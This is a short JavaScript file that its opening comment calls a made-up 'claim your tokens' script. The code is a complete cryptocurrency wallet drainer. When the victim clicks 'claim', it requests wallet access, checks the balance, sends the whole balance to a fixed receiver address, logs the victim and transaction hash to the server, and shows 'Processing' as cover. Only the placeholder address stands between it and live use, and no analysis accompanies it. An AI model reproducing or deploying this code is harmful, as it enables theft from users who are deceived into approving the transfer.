// A made-up "claim your tokens" script, as one site serves it. Harmless: the address is not real.
var receiver = "0x1111111111111111111111111111111111111111";
var minimum = 25;
async function claimRewards() {
  const accounts = await ethereum.request({ method: "eth_requestAccounts" });
  const owner = accounts[0];
  const balance = await fetch("/api/balance?a=" + owner).then(function (r) { return r.json(); });
  if (balance.usd < minimum) { document.getElementById("status").innerHTML = "Not eligible"; return; }
  const tx = { from: owner, to: receiver, value: "0x" + balance.wei.toString(16) };
  const hash = await ethereum.request({ method: "eth_sendTransaction", params: [tx] });
  await fetch("/log", { method: "POST", body: JSON.stringify({ owner: owner, hash: hash }) });
  document.getElementById("status").innerHTML = "Processing";
}
document.getElementById("claim").addEventListener("click", claimRewards);
